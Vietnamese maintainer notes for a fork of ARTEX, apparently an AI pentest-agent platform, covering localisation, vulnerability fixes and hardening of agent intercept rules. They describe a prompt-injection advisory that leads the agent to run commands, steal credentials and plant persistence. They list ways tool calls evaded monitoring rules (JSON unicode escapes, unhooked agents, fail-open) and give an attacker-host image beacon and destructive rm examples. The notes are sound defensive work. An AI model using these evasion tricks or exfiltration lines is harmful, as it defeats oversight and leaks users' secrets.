# ARTEX – English UI localisation & security hardening notes

Ngày: 2026-11-07 · Phạm vi: toàn bộ source `ARTEX-main` (Go backend + Next.js `web/`)

## 1. Chuyển giao diện sang tiếng Anh

**Nguyên tắc:** chỉ đổi chuỗi người dùng nhìn thấy, không đổi logic.

| Khu vực | Đã dịch |
|---|---|
| `web/src/**` (trừ `lib/mock/**`) | Toàn bộ text JSX, label, placeholder, toast, confirm, status/severity label, menu sidebar, trang login/setup, điều khoản sử dụng; locale `zh-CN` → `en-US` |
| `server/` | Thông báo lỗi API (`writeErr`), thông báo validation, reply của fallback chat, log message |
| `notify/`, `report/` | Template thông báo (Telegram/Email/Webhook/DingTalk/Feishu/WeCom), nhãn severity/status, report Markdown/CSV |
| `db/`, `config/`, `cmd/`, `selfupdate/`, `traffic/`, `evidence/`, `sidequestion/`… | Lỗi trả về UI, log, tên/mô tả agent built-in (seed), nhãn biến prompt |
| Script | `install.sh`, `start.sh`, `start.bat`, `update.sh`, `reset-password.sh`, `dev.sh`, `build.sh` (chỉ echo/prompt) |

**Cố ý giữ tiếng Trung** (vì là logic hoặc dữ liệu đã lưu):
- Toàn bộ **prompt / tool description / tool result gửi cho LLM** (`agent/`, `intercept/prompt.go`, `platform_tools.go`, `guard/`, `TrafficSearchDescription`…). Đây là quyết định của chủ dự án: LLM dùng là DeepSeek/GLM nên prompt tiếng Trung vẫn ổn, và các agent vẫn trao đổi với nhau bằng tiếng Trung. **Ngoại lệ (report ra tiếng Anh):** chỉ đổi phần chỉ định ngôn ngữ đầu ra, phần còn lại của prompt giữ nguyên:
  - Agent viết report lỗ hổng (`agent/promptcatalog.go: ReporterDefaultPrompt`): tiêu đề các mục đổi sang tiếng Anh (`## Overview`, `## Impact`, `## Steps to Reproduce`, `## Evidence`, `## PoC`, `## Root Cause`, `## Remediation`), kèm dòng yêu cầu viết toàn bộ report bằng tiếng Anh.
  - Agent retest (`agent/retester.go`): yêu cầu trả lời và ghi kết luận retest bằng tiếng Anh.
  - **Tên, loại và tóm tắt của finding** (cột *Vulnerability* trên trang Findings): agent ghi khi gọi `report_finding`.
    - `agent/finding_workflow.go` (`findingLanguageNote`) gắn thêm vào mô tả tool **lúc chạy** một dòng yêu cầu `name`/`vulnclass`/`summary` viết **bằng tiếng Anh**; `evidence` giữ nguyên văn.
    - Vì gắn bằng code nên áp dụng cả cho DB đã cài, không cần migration.
    - **Chỉ áp dụng cho finding mới.** Finding cũ vẫn tiếng Trung, có thể sửa tên trong form sửa ở trang Findings.
  - Report tổng hợp của task (`report/`) do code sinh ra nên đã là tiếng Anh. Các nội dung do LLM sinh khác (trả lời chat, tóm tắt intent, lý do kết thúc) vẫn tiếng Trung.
  - **Database đã cài từ trước:** prompt và tên agent được seed một lần vào DB, nên bản cài cũ vẫn giữ prompt tiếng Trung. Cần sửa trong **System → Agent** (`Report writer` / `Finding retest`), hoặc cài mới.
- Marker lưu trong DB hoặc được parse: `[模型]`, `实际操作：`, `备案`, tiền tố lệnh `意图`/`提示`, định dạng mention `@[漏洞#id …]` (UI hiển thị "Finding #id"), summary `工具 X 请求审批`, ghi chú phiên bản prompt `内置默认`.
- Comment trong code (để diff dễ review).
- **Mô tả tool trên trang System → Tools** (51 tool, 192 tham số): đây là text gửi cho LLM nên DB vẫn giữ tiếng Trung. UI có thêm **bản dịch chỉ để hiển thị** (`web/src/lib/tool-translations.ts`, sinh tự động, kèm hash của bản gốc):
  - Card tool, danh sách tool trong Agent editor và trang Intercept hiện tiếng Anh khi mô tả còn là bản mặc định.
  - Khi mở để sửa, ô gốc (gửi cho LLM) giữ nguyên, bên dưới có khung "English reference".
  - Nếu operator đã sửa mô tả, UI hiện đúng nội dung đã sửa và ghi chú rằng bản dịch tham khảo đã cũ.
  - Nếu sau này code đổi mô tả mặc định của tool, cần sinh lại file này, nếu không UI sẽ quay về hiện mô tả gốc.
- Mock data demo `web/src/lib/mock/*`, chỉ dùng khi `NEXT_PUBLIC_MOCK=1`.

**Thay đổi logic nhỏ để tương thích:**
- Các so khớp chuỗi giữa frontend và backend chấp nhận cả hai dạng Anh và Trung (`archive not found`/`归档不存在`, `already exists`/`已存在`). Backend tự đổi tên hội thoại khi tiêu đề là `New chat` hoặc `新对话` (dữ liệu cũ).
- `server/logsink.go`: thêm từ khoá tiếng Anh để phân loại mức log.

## 2. Lỗ hổng bảo mật đã fix

| # | Lỗ hổng | Severity | CVSS 3.1 | CWE | Trạng thái |
|---|---|---|---|---|---|
| 1 | Chiếm quyền setup lần đầu (`/api/auth/init` không cần xác thực) + CORS `*` → RCE qua MCP stdio | High | 8.1 `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` | CWE-306, CWE-942 | **Fixed** |
| 2 | API chấp nhận cookie `artex_token` (đọc được bằng JS, SameSite=Lax) → CSRF từ site cùng domain → RCE | High | 7.5 `AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` | CWE-352, CWE-1004 | **Fixed** |
| 3 | Không giới hạn số lần đăng nhập sai (username cố định `ARTEX`) | Medium | 5.9 `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N` | CWE-307 | **Fixed** |
| 4 | JWT nhận qua `?token=` ở mọi endpoint (lọt vào log, Referer, history) | Medium | 4.8 `AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N` | CWE-598 | **Fixed** |
| 5 | Thiếu anti-framing header (clickjacking) | Medium | 4.3 `AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N` | CWE-1021 | **Fixed** |
| 6 | Đổi mật khẩu không thu hồi token cũ (TTL 7 ngày) | Low | 3.7 `AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N` | CWE-613 | **Fixed** |
| 7 | `GET /api/mcp` trả secret (API key/Authorization header) dạng plaintext | Low | 2.7 `AV:N/AC:L/PR:H/UI:N/S:U/C:L/I:N/A:N` | CWE-200 | **Fixed** |
| 8 | `install.sh` publish Postgres ra `0.0.0.0:5432`; `config.json` chứa mật khẩu DB bị world-readable | Low | — | CWE-668, CWE-732 | **Fixed** |
| 9 | Container chạy root | Low | — | CWE-250 | Khuyến nghị (chưa đổi) |
| 10 | Self-update chỉ kiểm SHA256SUMS lấy từ chính release đó, không có chữ ký | Low | — | CWE-494 | Khuyến nghị (chưa đổi) |
| 11 | `docker-compose.yml` bind 8787 trên mọi interface | Info | — | CWE-668 | Khuyến nghị (chưa đổi) |

### Chi tiết các fix

1. **Setup token** (`server/auth_guard.go`, `server/auth.go: authInit`): khi chưa có mật khẩu admin, server sinh token ngẫu nhiên một lần (hoặc lấy từ env `ARTEX_SETUP_TOKEN`), in ra log và ghi vào `<keyDir>/setup.token` (quyền 0600; `keyDir` mặc định là thư mục chứa file thực thi, đổi bằng env `ARTEX_KEY_DIR` — Docker dùng `/app/keys`, mount từ `./keys`). `POST /api/auth/init` bắt buộc gửi `setup_token`, so sánh constant-time. Token bị huỷ sau khi setup thành công. Trang `/setup` có thêm ô "Setup token".
   **CORS** (`server/server.go: cors`): bỏ `*`. Chỉ trả `Access-Control-Allow-Origin` cho các origin trong `ARTEX_CORS_ORIGINS` (mặc định rỗng, production chạy same-origin). `dev.sh` tự set origin cho `next dev`.
2. **Bỏ cookie auth** (`extractToken`): backend chỉ nhận `Authorization: Bearer`. Frontend không ghi JWT vào cookie nữa, chỉ ghi cờ `artex_authed=1` (SameSite=Strict) cho middleware điều hướng. Cookie cũ vẫn được middleware chấp nhận để phiên hiện tại không bị vòng lặp redirect.
3. **Rate limit** (`loginLimiter`): sau 5 lần sai trong 15 phút từ cùng IP thì trả 429. Áp dụng cho login, change-password (mật khẩu cũ) và setup token. Lưu ý: nếu đặt sau reverse proxy thì mọi client chung IP proxy.
4. **Query token** chỉ được chấp nhận cho `GET /api/**/stream` và `/api/**/events` (EventSource).
5. **Header** `X-Frame-Options: DENY`, `CSP frame-ancestors 'none'`, `nosniff`, `Referrer-Policy: no-referrer` cho UI nhúng (`server/webui_embed.go`).
6. **Xoay khoá JWT** khi đổi mật khẩu (`rotateSigningKey`): mọi token cũ mất hiệu lực, phiên hiện tại nhận token mới.
7. **Mask secret MCP**: `GET /api/mcp` trả `******`. Khi lưu, giá trị `******` được giữ nguyên secret cũ (`restoreMaskedMCPEnv`).
8. `install.sh`: `-p 127.0.0.1:5432:5432`, `chmod 600 config.json`.

### Lỗ hổng thư viện bên thứ ba (SCA)

| Thành phần | Trước | Sau | Cách xử lý |
|---|---|---|---|
| `web/` (npm) | 26 lỗ hổng: 2 critical (`next` middleware bypass, `proxy-addr`), 15 high (`undici`, `postcss`, `sharp`, `systeminformation`, `zod`, `@modelcontextprotocol/sdk`…) | 6 (4 moderate, 2 low) | `npm audit fix` không nâng major (chỉ đổi `package-lock.json`, ví dụ next 16.2.9 → 16.4.5). 6 lỗ hổng còn lại nằm trong CLI `shadcn` (`minimatch`, `deepmerge`, `ts-morph`): chỉ dùng để sinh code lúc dev, không có trong bản build tĩnh. |
| Go modules | 3 lỗ hổng gọi tới được (`golang.org/x/net` v0.58.0, `klauspost/compress` v1.18.6) | 0 | Nâng `x/net` lên v0.62.0, `compress` lên v1.20.2 (kéo theo `x/crypto`, `x/sys`, `x/text`…). |
| Thư viện chuẩn Go | 10 lỗ hổng (`net/http`, `http2`, `crypto/tls`, `crypto/x509`, `mime/multipart`) trong go1.27.0 | — | **Build bằng Go ≥ 1.27.3** (hoặc bản vá mới nhất của 1.26.x như CI đang dùng `go-version: "1.26"`). Không cần sửa code. |
| `skills/api-recon/scripts` (puppeteer-core 23) | 10 high (`extract-zip`, `basic-ftp`, `zod`, `ip-address`) | Chưa đổi | Cần nâng major lên `puppeteer-core@^25.16`. Các lỗ hổng nằm ở đường tải trình duyệt/PAC proxy mà script không dùng. Nên nâng sau khi test lại skill. |

Lưu ý: frontend production là bản **static export** nhúng vào binary Go. Các lỗ hổng phía server của Next.js/Node chỉ ảnh hưởng khi chạy `next dev`/`next start`.

### Preset nhà cung cấp LLM (System → LLM → New)

`web/src/lib/llm-presets.ts` + form trong `system/llm/page.tsx`: thêm ô **Provider** (DeepSeek, Zhipu GLM BigModel, Z.ai GLM, Anthropic, OpenAI, Custom).
- Chọn provider sẽ tự điền **Format** và **Base URL**, đúng quy tắc ghép URL của backend (`/v1/messages`, `/chat/completions`, `/responses`). Đổi Format thì Base URL đổi theo.
- Danh sách **model gợi ý** hiện dạng chip, click để chọn. Đây là ảnh chụp tại thời điểm 11/2026, ví dụ DeepSeek `deepseek-v4-pro`/`deepseek-v4-flash` (tên `deepseek-chat`/`deepseek-reasoner` đã bị bỏ từ 07/2026), GLM `glm-5.3`/`5.2`/`5.1`. Nút ⟳ lấy danh sách chính xác từ API của nhà cung cấp vẫn là nguồn đáng tin nhất.
- Cảnh báo khi model ID có khoảng trắng hoặc ký tự full-width.
- Provider chỉ là công cụ hỗ trợ trên UI, **không lưu vào DB** và không đổi API hay backend. Config cũ được tự nhận diện provider dựa trên Base URL.
- Cần cập nhật `llm-presets.ts` khi nhà cung cấp đổi tên model.

### Sửa lỗi skill `scopesentry`

`skills/scopesentry/SKILL.md` có frontmatter hỏng: dòng `## name: scopesentry-mcp` và thiếu `---` đóng. Loader `norma` vì vậy hiểu YAML kéo dài tới đường kẻ ngang `---` trong thân bài, dẫn tới:
- skill không có description, nên agent không biết khi nào cần dùng;
- toàn bộ mục "1. 准备工作" (cấu hình endpoint MCP, API key) bị cắt khỏi hướng dẫn;
- mất khai báo `mcps: ScopeSentry` mà `db/db.go` (`builtinSkillVisibility`) đã mô tả.

Đã khôi phục frontmatter đúng chuẩn agentskills.io:
- `name: scopesentry`, trùng tên thư mục, vì ARTEX bật/tắt skill theo tên thư mục;
- `description`;
- `mcps: ScopeSentry`.

Khi skill được bật cho một agent, MCP ScopeSentry (nếu đã cấu hình và bật) sẽ tự kết nối và mở khoá tool lúc skill được gọi. Skill vẫn tắt mặc định, như trước.

### Sửa skill `playwright-cli` để dùng được ngay

Đã chạy thử trong image Docker và phát hiện 3 vấn đề khiến skill không dùng được:

| Vấn đề | Hậu quả | Cách sửa |
|---|---|---|
| CLI mặc định dùng Google Chrome (`/opt/google/chrome`), nhưng image chỉ cài Chromium | `playwright-cli open` lỗi ngay ở bước đầu | `Dockerfile`: `ENV PLAYWRIGHT_MCP_BROWSER=chromium` |
| CLI đi kèm `playwright-core` riêng, cần Chromium bản 1252, trong khi gói `playwright` cài bản 1254 | Báo "browser is not installed" | `Dockerfile`: thêm `playwright-cli install-browser chromium` |
| Khi bật ghi traffic, Chromium đi qua proxy MITM nhưng không tin CA của proxy (chỉ curl/python/node đọc các biến CA) | Mọi trang HTTPS báo `ERR_CERT_AUTHORITY_INVALID` | `agent/worker.go: proxyEnv` thêm `PLAYWRIGHT_MCP_IGNORE_HTTPS_ERRORS=true`, **chỉ khi** proxy ghi traffic đang bật |

Sau khi sửa, `playwright-cli open https://…` tải được trang, **và traffic của trình duyệt được ghi vào kho bằng chứng** (dùng được với `traffic_search`/`bind_finding_traffic`).

Ngoài ra:
- Mô tả skill được viết lại theo tình huống pentest: SPA, luồng đăng nhập, XSS phía client, cookie/CSP, bằng chứng. Đầu `SKILL.md` có thêm mục "Using it inside ARTEX".
- Skill được gán **một lần** cho Worker và Pentest khi cài mới (`seedPlaywrightSkillVisibilityV1`, cờ `skill_visibility_playwright_v1`). Nếu tắt đi thì lần khởi động sau không tự bật lại.

### Mở rộng mô tả skill `api-recon`

Mô tả gốc ("收集网站API接口时调用该skill。") quá hẹp, nên agent ít khi gọi skill này. Mô tả mới (vẫn tiếng Trung, 380 byte) nêu rõ:
- gọi khi target là Web site/ứng dụng (SPA, trang quản trị, portal, trang đăng nhập);
- skill thu thập được những gì;
- ưu tiên dùng khi phát hiện cổng web (80/443/8080).

Loader skill (`norma`) cắt mô tả ở **500 byte**, mà mỗi ký tự tiếng Trung chiếm 3 byte, nên mô tả nên dưới khoảng 160 ký tự tiếng Trung.

### Vá các đường lách intercept (rule kiểm soát hành vi agent)

Rà soát cơ chế intercept (`guard/`, `intercept/`) tìm ra các đường mà tool call của agent đi vòng qua rule. Đã vá các đường sau. Các thay đổi chỉ làm rule áp dụng đúng chỗ, **không thêm hay bớt rule nào**, nên không ảnh hưởng khả năng tìm lỗ hổng.

| # | Đường lách | Cách vá | File |
|---|---|---|---|
| 1 | **Planner và Main agent** có `Bash`/`Write`/`Edit`/`WebFetch`/`shell_open` nhưng session không gắn hook intercept | Gắn guard của task (`SetHooks`), kèm thông tin task để bản ghi intercept hiện đúng task | `agent/planner.go`, `agent/mainagent.go`, `server/task_llm.go`, `server/engine.go` (`taskGuardHooks`) |
| 2 | **Escape JSON:** với format OpenAI, chuỗi `arguments` model sinh ra được chuyển nguyên văn, nên một escape kiểu `\u0065` (chữ "e") che được từ khoá khỏi rule trong khi tool vẫn nhận chuỗi đã giải mã | Rule `tool_input` so khớp trên cả input gốc lẫn bản JSON đã chuẩn hoá (giải mã rồi mã hoá lại, không escape HTML) | `intercept/intercept.go` (`canonicalInput`, `ruleMatches`) |
| 3 | **Custom tool** loại `command`/`script`/`http` chạy Bash, Python hoặc HTTP trực tiếp; tên tool không nằm trong danh sách intercept | Trước khi thực thi, đánh giá intercept như một lệnh `Bash` tương đương: lệnh đã render; script dạng `python3 - <<'PY'…`; request HTTP dạng `curl -X … -d …`. Thêm `Guard.Evaluate` | `server/customtool.go`, `guard/guard.go` |
| 4 | **Tool MCP** (`mcp__*`: trình duyệt, ScopeSentry…) không có trong danh sách intercept và không chọn được trên UI | `IsToolEnabled` luôn trả về true cho tool có tiền tố `mcp__` | `intercept/intercept.go` |
| 5 | **Fail-open:** không tải được rule thì coi như không có rule, cho qua; không đọc được cấu hình tool thì coi như không intercept tool nào | Không tải được rule thì `deny` (fail-closed); không đọc được cấu hình tool thì dùng danh sách mặc định; regex hỏng (chỉ có thể do sửa DB trực tiếp) được ghi log. Kiểm tra regex khi lưu rule qua API đã có sẵn | `intercept/intercept.go` |

**Bộ rule chính sách 3 tiêu chí (seed tự động, migration `intercept_policy_rules_v4`):**
- **3 tiêu chí:** không brute-force OTP/tài khoản; không đổi/reset mật khẩu hệ thống/user; không xoá file/thư mục hệ thống (được xoá file do agent tự tạo).
- **Nơi lưu:** 11 rule `[Policy] …` nằm trong `db/policy_rules.json`, được embed vào binary (`db/policy_rules.go`).
- **Khi khởi động:** server tự thêm các rule còn thiếu (theo tên). Nó cũng tắt `[Built-in] Recursive force delete rm -rf` và `[Built-in] Delete critical system directories`, và thu hẹp phần `rm` của `[Built-in] Destructive system commands` về đúng `/`. Ba rule mặc định này **chỉ** bị chỉnh khi còn đúng pattern gốc, rule đã bị người vận hành sửa thì không động vào.
- **Kiểm thử:** 57 ca nên chặn/nên cho qua trong `db/policy_rules_test.go` (`TestPolicyRulesBehaviour`). Hướng dẫn chi tiết ở [docs/intercept-policy-rules.md](docs/intercept-policy-rules.md).
- Mọi rule bật/tắt/sửa được trên **System → Intercept rules**.
- **Migration v5 (`intercept_policy_rules_v5`, `db/policy_rules_v5.go`):** thu hẹp `[Policy] OTP brute-force loop`.
  - **Vấn đề:** bản v4 ghép từ khoá OTP với *mọi* vòng lặp. Khi chạy thật, nó chặn nhầm 2 script dò endpoint: danh sách đường dẫn có `/api/otp`, lặp `curl` qua từng đường dẫn.
  - **Sửa:** bản mới chỉ chặn khi có từ khoá OTP **kèm bộ sinh dãy số lớn** (`seq 0 999999`, `range(1000000)`, `{0000..9999}`, `itertools.product`, `%06d`/`{i:06}`/`zfill(6)`, `crunch`).
  - **Áp dụng:** chỉ cập nhật khi rule còn đúng pattern v4.
  - **Kiểm chứng:** 2 input thật bị chặn nhầm giờ được cho qua.
- **Migration v6 (`intercept_policy_rules_v6`, `db/policy_rules_v6.go`):** xử lý ranh giới dòng lệnh. Trong input JSON, xuống dòng là 2 ký tự `\n`, gây ra 2 lỗi:
  - Rule `rm` có thể khớp **vượt sang dòng sau** (vd. `rm -f $COOKIE_JAR` rồi dòng `curl … -o /dev/null`). Sửa: đoạn giữa không vượt qua dấu `\`.
  - Lệnh ở **đầu một dòng mới** không bị bắt, vì ký tự trước nó là `n` nên `\b` không khớp (vd. `cd /tmp` xuống dòng `rm -rf /etc/x` lọt qua). Sửa: rule `rm`, `find -delete` và SQL đổi mật khẩu được phép bắt đầu ngay sau `\n`.
  - Chỉ cập nhật khi rule còn đúng pattern trước đó. Bộ test lên 57 ca.
- **Migration v7 (`intercept_builtin_rules_v7`, `db/policy_rules_v7.go`):** rule mặc định `[Built-in] Shutdown / reboot` và nhánh `shutdown|reboot` của `[Built-in] Destructive system commands` khớp chữ trần, nên chặn nhầm vòng lặp GET dò endpoint (`/actuator/<word>`). Giờ chỉ chặn lệnh ở vị trí lệnh, lệnh gọi từ code, và POST tới `/shutdown`. Test `TestBuiltinShutdownRulesV7`.
- **Lưu ý khi chỉnh tay:** 2 rule mặc định `[Built-in] Recursive force delete rm -rf` và `[Built-in] Delete critical system directories` chặn rộng hơn tiêu chí 3.
  - Rule thứ hai còn mắc đúng lỗi vượt dòng ở trên. Khi chạy thật, nó chặn agent xoá file cookie tạm của chính agent.
  - v4 tắt sẵn 2 rule này. Nếu bật lại thì agent sẽ không dọn được file tạm của chính nó.

**Chưa thay đổi (theo quyết định của chủ dự án):**
- **LLM judge** giữ nguyên trạng thái tắt.
- **Agent Auto** tạo tool/MCP/skill **không** bắt buộc người duyệt, vì server chạy 24/7 không có người canh.

**Giới hạn còn lại:**
- Rule regex là danh sách đen nên chỉ là lớp phụ; lệnh có thể được viết theo nhiều cách tương đương.
- Rule chặn theo asset (Asset intercept) chỉ được kiểm khi tạo intent / thêm asset, không kiểm lúc chạy lệnh.
- Kiểm soát chính cho mạng nội bộ vẫn là firewall egress dạng allowlist và chạy ARTEX trong container ít quyền.

### Nguồn cập nhật trỏ về repo của fork

- **Nút Update:** `selfupdate/github.go` đổi `Repo` từ `Hinln/ARTEX` sang `trongkyKMA/ARTEX`. Vẫn là hằng số ghi cứng trong code (không cấu hình được), đúng lý do tác giả gốc nêu: cho cấu hình nguồn cập nhật là mở đường chạy code từ xa.
- **Workflow release:** job Docker đẩy image lên `ghcr.io/trongkykma/artex` bằng `GITHUB_TOKEN`, thay cho Docker Hub `autumn27/artex`.
- **Cách phát hành và dùng nút Update:** xem `docs/HUONG-DAN.md` §11.
- **Khuyến nghị còn mở:** bản cập nhật mới chỉ kiểm checksum, chưa có chữ ký số.

### Đợt rà soát 12/2026: GHSA-9fqx-7xv3-gj58 và các lỗ hổng khác

**Bối cảnh.** Advisory [GHSA-9fqx-7xv3-gj58](https://github.com/BaaRai/ARTEX/security/advisories/GHSA-9fqx-7xv3-gj58) (repo upstream `BaaRai/ARTEX`, cùng module Go `github.com/Autumn-27/artex`):
- **Lỗi:** prompt injection trên trang target khiến agent chạy lệnh shell trên máy quét, đọc credential của task khác và cài file để duy trì truy cập.
- **Mức độ:** 9.6, `AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H`, CWE-1427 và CWE-250. Ảnh hưởng `<= 0.7.0`, vá ở 0.7.1.

Bản fork này là **0.3.15** nên bị ảnh hưởng, và còn nặng hơn 0.7.0:
- lệnh của agent chạy **bằng root**, cùng user với server;
- biến môi trường chứa DSN Postgres và API key bị kế thừa sang lệnh của agent;
- tool file đọc được `jwt.key`, nên agent giả mạo được JWT admin.

Upstream 0.7.1 giải quyết bằng kiến trúc sandbox mới (worker container theo task cùng egress proxy), không port nguyên được vào 0.3.15. Bản vá dưới đây đạt cùng mục tiêu trong một container.

| # | Lỗ hổng | Severity | CVSS 3.1 | CWE | Cách vá | File |
|---|---|---|---|---|---|---|
| 1 | **GHSA-9fqx-7xv3-gj58:** lệnh của agent chạy bằng user của server (root trong Docker), đọc được khoá JWT, khoá CA của proxy MITM, transcript, traffic của mọi task; dùng chung HOME nên cài được file chạy ở task sau | Critical | 9.6 `AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H` | CWE-1427, CWE-250 | **Hạ quyền:** mọi tiến trình agent khởi chạy (Bash/shell qua shim `bash` trên PATH, custom tool Python, MCP stdio) đi qua `artex-exec` (`setpriv`), chạy bằng **UID riêng cho từng task** (`20000 + taskID`; chat dùng 10001, MCP stdio dùng 10002) với `no_new_privs`. Chỉ giữ `CAP_NET_RAW` để nmap `-sS`/`-O` và ping vẫn chạy. Thư mục task và HOME riêng (`tasks/<id>/.home`) có quyền 0700. Phần nội bộ của `data/` (transcript, traffic, evidence, store) chỉ root đọc được. | `execpriv/`, `docker/artex-exec`, `docker/bash-shim`, `Dockerfile`, `agent/{worker,planner,mainagent,chat}.go`, `server/{customtool,mcpdiscover}.go` |
| 2 | Secret trong biến môi trường (`ARTEX_PG_DSN` chứa mật khẩu DB, `*_API_KEY`, `ARTEX_UPDATE_GITHUB_TOKEN`, `ARTEX_SETUP_TOKEN`) bị kế thừa sang mọi tiến trình của agent | High | 8.7 `AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:N` | CWE-526 | `secretenv.Scrub()` chạy ngay khi khởi động: snapshot các secret rồi `Unsetenv`. Code cần secret đọc qua `secretenv.Get`. | `secretenv/`, `cmd/artex/main.go`, `agent/provider.go`, `config/config.go`, `server/auth_guard.go`, `selfupdate/github.go` |
| 3 | Tool file (`Read/Write/Edit/MultiEdit/LS/Glob/Grep`) chạy **trong tiến trình server**, nên hạ quyền không áp dụng cho chúng; đọc được `jwt.key`, `config.json`, `/proc/*/environ`; ghi đè được skill hoặc binary | High | 8.1 | CWE-22, CWE-668 | **Chặn đường dẫn ngay trong code** (không phải rule DB, nên không tắt được trên UI):<br>• cấm đọc thư mục khoá, file config, `/proc`, `/sys` và phần nội bộ của `data/`;<br>• Glob/Grep không được quét thư mục chứa các vùng đó;<br>• chỉ được ghi trong `data/tasks`, `data/sessions` và thư mục tạm;<br>• resolve symlink nên không đi vòng được bằng symlink đặt trong thư mục làm việc. | `execpriv/pathguard.go`, `guard/guard.go` |
| 4 | DoS không cần đăng nhập: `/api/auth/*` decode body JSON không giới hạn, kiểm tra lockout đứng sau decode | High | 7.5 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` | CWE-770 | Body của `/api/auth/*` giới hạn 16 KiB và phải gửi xong trong 30 giây. Kiểm tra lockout trước khi decode. Mọi `decode()` giới hạn 32 MiB. | `server/auth.go`, `server/server_mgmt.go` |
| 5 | Custom tool: giá trị tham số chứa placeholder bị thay lần hai, bên trong dấu nháy của tham số khác, dẫn tới chèn lệnh shell (upstream PR #575) | High | 7.3 | CWE-78 | `renderTemplate` thay trong một lượt, không quét lại giá trị đã thay | `server/customtool.go` |
| 6 | Khoá riêng CA của proxy MITM (`mitmproxy-ca.pem`, quyền 0644) và traffic đã ghi (chứa credential của target) đọc được bởi mọi user và qua file manager | Medium | 5.5 | CWE-732 | Thư mục `traffic/` và `_ca` có quyền 0700, khoá 0600. Agent chỉ nhận **bản copy chứng chỉ** ở `data/public/`. | `traffic/traffic.go` |
| 7 | Markdown tự tải ảnh từ ngoài: output agent bị prompt injection có thể chèn `![](https://attacker/?d=…)` làm beacon hoặc kênh rò dữ liệu khi người vận hành xem | Low | 3.1 | CWE-201 | Ảnh hiển thị thành link. Thêm CSP đầy đủ cho UI: `connect-src 'self'`, `img-src 'self' data: blob:`, `object-src 'none'`, `base-uri 'none'`… | `web/src/components/markdown.tsx`, `server/webui_embed.go` |
| 8 | Mật khẩu DB bị ghi vào log khi DSN ở dạng `host=… password=…` | Low | 3.3 | CWE-532 | `Redact` che từ khoá `password=` | `config/config.go` |
| 9 | Thư viện: `gorilla/websocket` 1.5.3 (GO-2026-6278); thư viện chuẩn Go 1.27.0 có 12 lỗ hổng (net/http, http2, crypto/tls, crypto/x509, textproto); npm `cross-spawn` 7.0.6 (critical, qua CLI dev `shadcn`) cùng 4 lỗ hổng moderate | Medium | — | — | Nâng websocket lên `v1.5.4-0.20240701034025-d67f41855da4`; `go.mod` thêm `toolchain go1.27.4` (Go tự tải khi build); `npm audit fix` (chỉ đổi lockfile), kết quả **0 lỗ hổng** | `go.mod`, `go.sum`, `web/package-lock.json` |

**Kiểm chứng bằng container Linux chạy root** (`execpriv/sandbox_linux_test.go`). Test đi đúng đường lệnh của agent đi: `bash`, rồi shim, rồi `setpriv`:
- shell chạy bằng UID của task, kể cả `bash` lồng bên trong;
- **không** đọc được `jwt.key`, transcript, khoá CA hay file của task khác, không liệt kê được `data/`, không đọc được `/proc/1/environ`, không ghi được vào `/usr/local/bin`;
- `env` không còn secret; `NoNewPrivs=1`; chỉ còn `CAP_NET_RAW`, raw socket vẫn tạo được.

**Kiểm chứng trên image thật** (`docker-build.sh`, chạy cùng Postgres):
- log khởi động có `exec sandbox on` và `removed 3 secret variable(s)`;
- gọi API test custom tool loại `command` và `script`: chạy bằng UID 10001; `jwt.key`, `/app/keys`, `/proc/<pid>/environ`, khoá CA đều trả về *Permission denied*; `env` không còn secret;
- Chromium headless và `nmap -sS` vẫn chạy được;
- body 100 KB gửi tới `/api/auth/login` bị trả 400;
- UI (Login, Tasks, Dashboard, Chat) chạy bình thường với CSP mới, console không có lỗi.

**Kết quả test:**
- `go test -p 1 ./...` (Postgres tạm): tập test fail **giống hệt** bản gốc (HEAD), đều là lỗi có sẵn trên Windows.
- `tsc`, `next build` (static export) và `node --test` (7/7): pass.

**Ảnh hưởng vận hành:**
- Hạ quyền chỉ bật khi chạy **Linux, bằng root, và có `/usr/local/bin/artex-exec`**, tức là image Docker. Tắt bằng `ARTEX_EXEC_SANDBOX=off` (không khuyến nghị).
- Chạy binary trực tiếp (`install.sh` native, Windows) thì vẫn có chặn đường dẫn và xoá secret khỏi env. Tuy vậy lệnh shell vẫn chạy cùng user với server, và `/proc/<pid>/environ` vẫn giữ môi trường **ban đầu**. **Nên chạy bằng Docker.**
- Muốn giao file cho agent dùng (wordlist, API spec…) thì đặt vào `data/uploads/`: agent đọc được, không ghi được.
- Chat dùng chung UID 10001 giữa các hội thoại, các task thì tách riêng.
- Chromium của Playwright chuyển sang `/ms-playwright` để UID không phải root vẫn chạy được.
- Muốn bỏ cả `CAP_NET_RAW` (agent mất nmap SYN/OS scan nhưng không sniff được mạng trong container) thì đặt `ARTEX_EXEC_CAPS=` (rỗng).
- **Sau khi nâng cấp:** nên xoá các file lạ trong `data/tasks/*/` và `/tmp` mà task cũ có thể đã cài (theo khuyến nghị của advisory).

**Chưa thay đổi, chỉ ghi nhận:**
- **Low, CWE-522:** đổi `base_url`/`url` của LLM profile, MCP hoặc ScopeSentry mà giữ nguyên secret cũ thì secret được gửi tới địa chỉ mới (`/api/llm/test`, `/api/llm/models`, `restoreMaskedMCPEnv`, `sync/scopesentry`). Cần JWT admin, mà JWT admin vốn đã chạy được lệnh, nên đây chỉ là phòng thủ chiều sâu.
- JWT nằm trong `?token=` của SSE: sẽ bị ghi vào access log nếu đặt sau reverse proxy. Nên tắt log query string ở proxy.
- Proxy ghi traffic (`:8788`) không có xác thực. Compose chỉ publish ra `127.0.0.1` của host, **không** đổi sang `0.0.0.0`.

### Giảm chặn nhầm của intercept rule (migration v8, 12/2026)

Lấy 351 lần bị chặn trên server thật (07/11 → 08/12/2026), chạy lại qua pattern mới bằng đúng engine RE2 của ARTEX: còn **151** lần bị chặn, phần còn lại đều là thao tác bị cấm thật (gửi mật khẩu mới tới API reset/đổi mật khẩu, gọi endpoint xoá, đoán OTP, HTTP `DELETE`, payload `DROP TABLE`).

